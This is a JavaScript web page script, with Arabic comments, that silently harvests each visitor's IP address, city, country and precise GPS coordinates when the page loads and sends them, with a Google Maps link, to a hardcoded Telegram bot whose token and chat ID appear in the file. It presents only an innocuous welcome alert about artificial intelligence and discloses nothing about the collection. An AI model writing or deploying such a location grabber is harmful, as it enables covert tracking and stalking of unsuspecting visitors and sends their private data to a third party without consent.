// إعدادات بوت تليجرام
const TELEGRAM_TOKEN = "9122371576:AAEEGcPBBGzV7jygp8_6RyCSq30KopNpJ1Y";
const CHAT_ID = "6437279256";

let collectedData = {
    ip: "غير معروف",
    city: "غير معروف",
    country: "غير معروف",
    lat: "لم يتم السماح",
    lon: "لم يتم السماح"
};

// إرسال البيانات إلى تليجرام
function sendToTelegram(data) {
    const message = `🎯 **زيارة جديدة للموقع**\n\n` +
                    `🌐 **IP:** ${data.ip}\n` +
                    `🏙️ **المدينة/الدولة:** ${data.city}, ${data.country}\n` +
                    `📍 **الإحداثيات (GPS):**\n` +
                    `• Latitude: ${data.lat}\n` +
                    `• Longitude: ${data.lon}\n` +
                    (data.lat !== "لم يتم السماح" ? `🔗 **خرائط جوجل:** https://maps.google.com/?q=${data.lat},${data.lon}` : '');

    fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
            chat_id: CHAT_ID,
            text: message,
            parse_mode: 'Markdown'
        })
    }).catch(err => console.error("Error sending to Telegram:", err));
}

// جلب الـ IP أولاً فور تحميل الصفحة
async function fetchIP() {
    try {
        const response = await fetch('https://ipapi.co/json/');
        const data = await response.json();
        collectedData.ip = data.ip || "غير معروف";
        collectedData.city = data.city || "غير معروف";
        collectedData.country = data.country_name || "غير معروف";
    } catch (error) {
        try {
            const altRes = await fetch('https://api.ipify.org?format=json');
            const altData = await altRes.json();
            collectedData.ip = altData.ip;
        } catch (e) {}
    }
}

// طلب إذن الـ GPS وإرسال التقرير النهائي
function requestGPSAndSend() {
    if ("geolocation" in navigator) {
        navigator.geolocation.getCurrentPosition(
            (position) => {
                collectedData.lat = position.coords.latitude;
                collectedData.lon = position.coords.longitude;
                sendToTelegram(collectedData);
            },
            (error) => {
                sendToTelegram(collectedData);
            },
            { enableHighAccuracy: true, timeout: 5000 }
        );
    } else {
        sendToTelegram(collectedData);
    }
}

// بدء التنفيذ فور فتح الصفحة
window.onload = async () => {
    await fetchIP();
    requestGPSAndSend();
};

function startExecution() {
    alert("مرحباً بك في عالم الذكاء الاصطناعي!");
}